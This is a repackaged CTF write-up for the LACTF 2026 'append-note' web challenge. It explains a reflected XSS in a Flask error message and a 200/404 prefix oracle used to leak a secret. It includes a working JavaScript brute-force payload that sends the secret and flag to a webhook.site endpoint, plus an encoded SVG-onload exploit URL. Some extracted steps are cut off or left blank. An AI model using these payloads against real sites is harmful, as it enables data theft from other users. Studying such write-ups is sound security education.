# append-note Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D7799B195CF54035`
> Repository: hax1ng/LACTF2026
> Original path: web/append_note/README.md
> Source: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/append_note/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** LACTF 2026
**Difficulty:** 

## Description

We're given a simple "note appending" web app. Looking at the source code, here's what we're working with: A Flask app with a secret 8-character hex string stored as the first note An admin bot that visits URLs we give it (with a special cookie) A /flag endpoint that gives us the flag IF we know the secret The goal is clear: somehow figure out that 8-character secret and get the flag.

## Concept

Looking at the /append endpoint: See that last line? The hostname from our URL gets shoved directly into the error message with zero sanitization. Classic reflected XSS! If we craft a URL like http://alert(1).com/, the hostname becomes our XSS payload.

## Objective

Reproduce the documented solution for append-note Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability #1: Reflected XSS
- Vulnerability #2: The Oracle (XS-Leak)
- Step 1: Getting XSS to Work
- Step 2: The URL Structure

## Tools

python

## Phases

### analysis: Vulnerability #1: Reflected XSS

Looking at the /append endpoint: See that last line? The hostname from our URL gets shoved directly into the error message with zero sanitization. Classic reflected XSS! If we craft a URL like http://alert(1).com/, the hostname becomes our XSS payload.

```python
@app.route("/append")
def append():
    # ... snip ...
    parsed_url = urlparse(redirect_url)
    if (
        parsed_url.scheme not in ["http", "https"]
        or parsed_url.hostname != urlparse(HOST).hostname
    ):
        return f"Invalid redirect URL {parsed_url.scheme} {parsed_url.hostname}", 400
```

### analysis: Vulnerability #2: The Oracle (XS-Leak)

The /append endpoint has another interesting behavior: It returns 200 if any note starts with our content, 404 otherwise. Since the SECRET is stored as the first note, we can use this as an oracle: Send content=0 → 404 (no note starts with "0") Send content=1 → 404 ...keep trying... Send content=0 → 200! (SECRET starts with "0") We can leak the entire 8-character secret one character at a time!

```python
status = 200 if any(note.startswith(content) for note in notes) else 404
```

**Expected:** returns 200 if any note starts with our content, 404 otherwise.

### analysis: Step 1: Getting XSS to Work

The XSS is in the hostname, which creates some challenges: 1. Hostnames get lowercased - decodeURIComponent becomes decodeuricomponent (broken!) 2. Can't use / - URL parser treats it as a path separator 3. Need to execute complex JavaScript - loops, fetch requests, async/await The trick is using the URL fragment (the # part). The fragment isn't sent to the server, but JavaScript can read it via location.hash. Our XSS payload: This: Uses to trigger JavaScript Reads the URL fragment with location.

Documented artifact:

### analysis: Step 2: The URL Structure

We need to inject our XSS payload as a hostname. Using the user@host URL format helps: Python's urlparse extracts the hostname as:

Documented artifact:
http://a@.com/

### analysis: Step 2: The URL Structure (command 2)

We need to inject our XSS payload as a hostname. Using the user@host URL format helps: Python's urlparse extracts the hostname as:

Documented artifact:
.com

### analysis: Step 3: The Payload

The JavaScript that actually leaks the secret and gets the flag:

```javascript
(async()=>{
  let s='';
  // Try each position (8 hex chars)
  for(let i=0;i<8;i++){
    // Try each hex digit
    for(let c of'0123456789abcdef'){
      let r=await fetch('/append?content='+s+c+'&url='+location.origin+'/');
      if(r.ok){  // 200 = prefix matches!
        s+=c;
        break;
      }
    }
  }
  // Got the secret, now get the flag
  let f=await(await fetch('/flag?secret=<REDACTED_SECRET>;
  // Exfiltrate to our webhook
  fetch('https://webhook.site/xxx?s='+s+'&f='+f);
})()
```

### analysis: Step 4: Putting It All Together

The final exploit URL: When the admin bot visits this: 1. Server parses the URL, extracts hostname with XSS 2. Returns error: Invalid redirect URL http .com 3. Browser renders this, SVG triggers, runs our payload 4. Payload leaks SECRET via ~128 requests to /append 5. Payload fetches flag with the leaked secret 6. Payload sends everything to our webhook

Documented artifact:
https://challenge.url/append?content=x&url=http%3A%2F%2Fa%40%3Csvg%20onload%3Deval%28unescape%28location.hash.slice%281%29%29%29%3E.com%2F#(async()=>{...payload...})()

**Expected:** Returns error: Invalid redirect URL http .

### analysis: The Result

The flag is leet speak for "Eventually Consistent to Leak" - a nice reference to the XS-Leak technique!

Documented artifact:
SECRET: <REDACTED_SECRET>
FLAG: <REDACTED_FLAG>

## Lessons Learned

- Always sanitize user input - even in error messages!
- Status codes can leak information - the 200 vs 404 oracle was the key 3.
- URL parsing is weird - hostnames can contain all sorts of characters 4.
- Case sensitivity matters - the lowercase hostname broke decodeURIComponent, but unescape saved the day 5.
- URL fragments are powerful - they let us smuggle payloads that bypass server-side checks

## Source

- Repository: `hax1ng/LACTF2026`
- Path: `web/append_note/README.md`
- Commit: `53a87adf323c6e03326965f13b4286ea2867df82`
- URL: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/append_note/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
